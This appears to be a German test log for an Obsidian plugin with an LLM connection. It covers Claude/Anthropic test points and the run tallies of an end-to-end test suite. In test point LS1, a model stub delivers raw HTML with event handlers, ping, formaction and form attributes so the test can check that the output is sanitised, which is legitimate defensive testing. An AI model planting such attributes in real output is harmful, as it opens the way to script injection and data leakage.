CL1 bis CL3 laufen gegen den Anthropic-Modus des zentralen LLM-Stubs, mit einem Fake-Manager, dessen Endpunkt `transport: "anthropic"` trägt. CL1: das Plugin wählt den Endpunkt (Familie `claude`, Backend `anthropic`), und `list()` des Fakes liefert ihn ohne `transports` nicht. CL2: Messages-API mit `x-api-key`, `anthropic-version` und Browser-Header, `max_tokens`, ohne `temperature` und `top_p`, mit Denken im Denkblock. CL3: ein Fehler mitten im Strom (`overloaded_error`) lässt das Panel in `is-error` mit der Meldung der API, das Teilergebnis bleibt. Gegenprobe: ohne `anthropic: true` in `main.ts` sind CL2 und CL3 rot, mit ihm grün.

| Lauf | Stand | Bilanz |
|---|---|---|
| Baseline 20:52 | Pin 0.60.1/0.27.1 | 58 grün · 0 rot · 1 übersprungen · 0 nichts gemessen von 59 |
| Gemma-Gegenprobe | Pin 0.60.1/0.27.1, T1/T1b neu | 58 grün · 2 rot (T1, T1b) · 1 übersprungen von 61 |
| nach der Hebung | Pin 0.61.0/0.28.0, `onContentReset` | 60 grün · 0 rot · 1 übersprungen von 61 |
| Pflichtpunkte über den Baustein | wie zuvor, B10b neu | 61 grün · 0 rot · 1 übersprungen von 62 |
| Claude-Pilot | Pin 0.62.0/0.28.1, CL1–CL3 neu | 64 grün · 0 rot · 1 übersprungen von 65 |

LS1 (seit Welle 37 am Eingangsweg) misst, was ein Modell erreichen kann: Der Stub antwortet mit rohem HTML (`onclick`, `onmouseover`, `ping`, `formaction`, `<form>`, `form`, `commandfor`, `command`, `popovertarget`, `popovertargetaction`, `label for`, ein https-Link), gezählt wird im laufenden Strom (`.okit-prompt-panel-stream .okit-stream-body`) und nach dem Lauf in der Vorschau (`.lt-result`). Erwartung: an beiden Orten form 0, formaction 0, on* 0, ping 0, Seitenbezug-Attribute 0, Marker nicht ausgeführt, der Text lesbar. Gegenprobe im Punkt: dasselbe HTML per `innerHTML` außerhalb behält alle Marker, sonst „nichts gemessen“. Bis Welle 36 setzte der Punkt das HTML per `innerHTML` in den Antwortbereich, den ein Beobachter im Strom überwachte; seit dem Kit-Rahmen ist der Strom reiner Text und `renderMarkdownGuarded` wacht nur während des Renderns der Vorschau, diesen Beobachter gibt es nicht mehr. Das Kappen selbst prüfen die Tests des Kits (`dom-guard`).

| Lauf | Stand | Bilanz |
|---|---|---|
| Linkschutz neu | Pin code-kit 0.68.0 / obsidian-kit 0.88.0 (Einzelpins), LS1 neu | 76 grün · 0 rot · 1 übersprungen · 0 nichts gemessen von 77 |
| Linkschutz-Gegenprobe | alte Vendor-Dateien, LS1 neu | 75 grün · 1 rot (LS1: Anker behielt `onclick`/`ping`, form 1, formaction 1, on* 2, ping 1, Seitenbezug-Attribute 6) · 1 übersprungen von 77 |
| Gruppen je Endpunkt (2026-11-14) | Pin obsidian-kit 0.89.0, GR1–GR3 neu (Fake-Manager mit `fakeManagerAendere`, Port 9770) | 79 grün · 0 rot · 1 übersprungen · 0 nichts gemessen von 80 |
| Gruppen-Gegenproben (2026-11-14) | `--mutation endpoints` / `--mutation abo` | endpoints: GR1 rot, GR2 und GR3 nichts gemessen (Ausgangslage fehlt); abo: GR1 und GR2 grün, GR3 rot |
| Kit-Rahmen, Nachlauf Welle 37 (2026-11-25) | Pin obsidian-kit 0.111.0 / code-kit 0.91.0, Port 9820, `messlauf.sh`; C4 neu (Neue Notiz legt an), C12 neu (Markierung ersetzen, Cmd+Z), C11 misst am Rumpf des Antwortbereichs, LS1 am Eingangsweg, P2 sucht den Dialog auch im aktiven Fenster | erster Lauf 80 grün · 1 rot (P2: Dialog im aktiven Fenster, nicht im Hauptfenster) von 81; danach 81 grün · 0 rot · 0 übersprungen · 0 nichts gemessen von 81 |
| Prüfbilder vor dem Release, Nachlauf Welle 37 (2026-11-25) | Port 9820, `messlauf.sh`; B5b neu (Sendeknopf heißt vor der ersten Runde „Tune“), B6b neu (Preset-Klick zeichnet Chip und Regler sofort neu), C3 misst den neuen Schnappschuss statt der Zahl (die Staffelung hält sechs Stände „heute“) | vor dem Fix 81 grün · 2 rot (B6b: „Neutral“, Regler 0/0/0/0; C3: Schnappschüsse 7 → 7) von 83; nach dem Fix 83 grün · 0 rot · 0 übersprungen · 0 nichts gemessen von 83 |
